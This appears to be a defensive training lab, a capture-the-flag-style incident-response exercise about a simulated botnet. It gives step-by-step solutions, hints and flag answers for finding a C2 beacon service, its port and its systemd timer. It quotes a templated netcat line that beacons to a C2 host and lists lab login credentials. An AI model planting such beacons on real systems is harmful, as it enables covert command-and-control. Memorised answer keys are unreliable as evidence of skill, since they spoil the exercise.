### INFO_LEVEL
**Scenario Title:** Octopus-Rex Botnet Investigation

**Scenario Description:**
You are an incident responder tasked with investigating a compromised network infected with the Octopus-Rex botnet. Your goal is to identify and analyze the botnet's behavior, including its command-and-control (C2) communication, persistence mechanisms, and any malicious activities it performs.

**Learning Objectives:**
- Enumerate and analyze running services to identify suspicious activities.
- Investigate systemd services and timers to uncover persistence mechanisms.
- Analyze network communication to identify C2 beaconing and attack flooding.

### ACCESS_LEVEL
**Entry Host:** bot1
**Username:** cyrano
**Password:** cyrano
**Access Method:** SSH

### TRAINING_LEVEL 1
**Task Description:**
Security monitoring has detected an unusual network-facing component on the compromised host. Investigate the running services and identify the service responsible for sending beacon periodically to the C2 Server.

**Step-by-Step Solution:**
1. **List all systemd services:**
   ```bash
   systemctl list-units --type=service --all
   ```
   This command will display all systemd services, including inactive ones.

2. **Identify suspicious services:**
   Look for services with unusual names or descriptions. Pay attention to services that might be related to network communication or system health monitoring.

3. **Check the status of suspicious services:**
   ```bash
   systemctl status <service_name>
   ```
   Replace `<service_name>` with the name of the suspicious service identified in the previous step. This command will provide detailed information about the service, including its execution path and recent logs.

4. **Inspect the service unit file:**
   ```bash
   systemctl cat <service_name>
   ```
   This command will display the contents of the service unit file, which includes the `ExecStart` directive specifying the path of the script launched by the service.

5. **Analyze the script:**
   ```bash
   cat /usr/local/lib/.botcache/beacon.sh
   ```
   This script is responsible for sending beacon messages to the C2 server. The hidden flag is the name of the service responsible for this activity.

**Hidden Flag:**
The hidden flag is the name of the service responsible for sending beacon periodically to the C2 Server. In this case, the flag is `bot-beacon.service`.

**Hints:**
1. Use `systemctl list-units --type=service --all` to list all systemd services.
2. Look for services with unusual names or descriptions related to network communication or system health monitoring.
3. Use `systemctl status <service_name>` to check the status of suspicious services and identify the service responsible for beaconing.

### TRAINING_LEVEL 2
**Task Description:**
An unfamiliar network service appears to be involved in unauthorized communication with an external system. Investigate the service and determine the network port associated with this communication.

**Step-by-Step Solution:**
1. **Identify the suspicious service:**
   From the previous task, you identified the service `bot-beacon.service` as responsible for sending beacon messages to the C2 server.

2. **Inspect the service unit file:**
   ```bash
   systemctl cat bot-beacon.service
   ```
   This command will display the contents of the service unit file, which includes the `ExecStart` directive specifying the path of the script launched by the service.

3. **Analyze the script:**
   ```bash
   cat /usr/local/lib/.botcache/beacon.sh
   ```
   This script is responsible for sending beacon messages to the C2 server. The script contains the following line:
   ```bash
   nc -w 5 {{ c2_host | quote }} {{ c2_port | int }} 2>/dev/null || true
   ```
   The `{{ c2_port | int }}` variable is replaced with the actual port number used for communication with the C2 server.

4. **Determine the C2 port number:**
   The port number used for communication with the C2 server is `2222`.

**Hidden Flag:**
The hidden flag is the network port associated with the C2 communication. In this case, the flag is `2222`.

**Hints:**
1. Use `systemctl cat bot-beacon.service` to inspect the service unit file.
2. Analyze the script `/usr/local/lib/.botcache/beacon.sh` to identify the network port used for communication with the C2 server.
3. Look for the `nc -w 5 {{ c2_host | quote }} {{ c2_port | int }} 2>/dev/null || true` line in the script to determine the port number.

### TRAINING_LEVEL 3
**Task Description:**
Investigators suspect that the C2 beacon service automatically resumes after the system starts and continues to execute periodically. Determine which system component is responsible for scheduling this activity.

**Step-by-Step Solution:**
1. **List all systemd timers:**
   ```bash
   systemctl list-timers --all
   ```
   This command will display all systemd timers, including inactive ones.

2. **Identify the timer associated with the suspicious service:**
   Look for timers with names related to the `bot-beacon.service`. In this case, the timer is `bot-beacon.timer`.

3. **Inspect the timer unit file:**
   ```bash
   systemctl cat bot-beacon.timer
   ```
   This command will display the contents of the timer unit file, which includes the `OnCalendar` directive specifying the schedule for the timer.

4. **Analyze the timer schedule:**
   The timer unit file contains the following line:
   ```bash
   OnCalendar={{ beacon_schedule }}
   ```
   The `{{ beacon_schedule }}` variable is replaced with the actual schedule used for the timer. In this case, the schedule is `*:0/1`, which means the timer triggers every minute.

**Hidden Flag:**
The hidden flag is the name of the timer responsible for scheduling the C2 beacon service. In this case, the flag is `bot-beacon.timer`.

**Hints:**
1. Use `systemctl list-timers --all` to list all systemd timers.
2. Look for timers with names related to the `bot-beacon.service`.
3. Use `systemctl cat bot-beacon.timer` to inspect the timer unit file and identify the schedule for the timer.